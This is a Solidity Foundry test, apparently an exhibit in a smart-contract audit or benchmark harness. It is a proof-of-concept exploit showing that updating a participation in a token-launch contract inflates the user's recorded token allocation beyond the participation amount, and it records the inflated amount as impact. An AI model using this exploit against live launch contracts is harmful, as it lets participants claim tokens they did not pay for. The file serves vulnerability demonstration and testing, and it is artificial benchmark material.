// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_175_L02_r4 is ExhibitHarness {
    bytes32 constant HIGH_GROUP = keccak256("high-price-group");
    bytes32 constant PART_ID_1 = keccak256("part-1");
    bytes32 constant PART_ID_2 = keccak256("part-2");
    bytes32 constant USER_ID = keccak256("attacker-user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);

        bytes32 groupId = _createHighPriceGroup();
        uint256 initialTokens = 1e15;
        uint256 updatedTokens = 2e15;

        _participate(groupId, PART_ID_1, initialTokens);
        _update(groupId, PART_ID_1, PART_ID_2, updatedTokens);

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        uint256 recorded = launch.getUserTokensByLaunchGroup(groupId, USER_ID);

        assertEq(info.tokenAmount, updatedTokens, "participation token amount mismatch");
        assertEq(recorded, initialTokens + 1e18, "currency delta was added to user tokens");
        assertGt(recorded, info.tokenAmount, "user allocation was not inflated");

        _impact("broken_invariant", 1);
        _impact("inflated_token_amount", recorded - info.tokenAmount);
    }

    function _createHighPriceGroup() private returns (bytes32) {
        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 1000 * 10 ** launch.tokenDecimals(),
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(HIGH_GROUP, address(currency), cfg, settings);
        return HIGH_GROUP;
    }

    function _participate(bytes32 groupId, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(bytes32 groupId, bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user1);
        launch.updateParticipation(req, sig);
    }
}
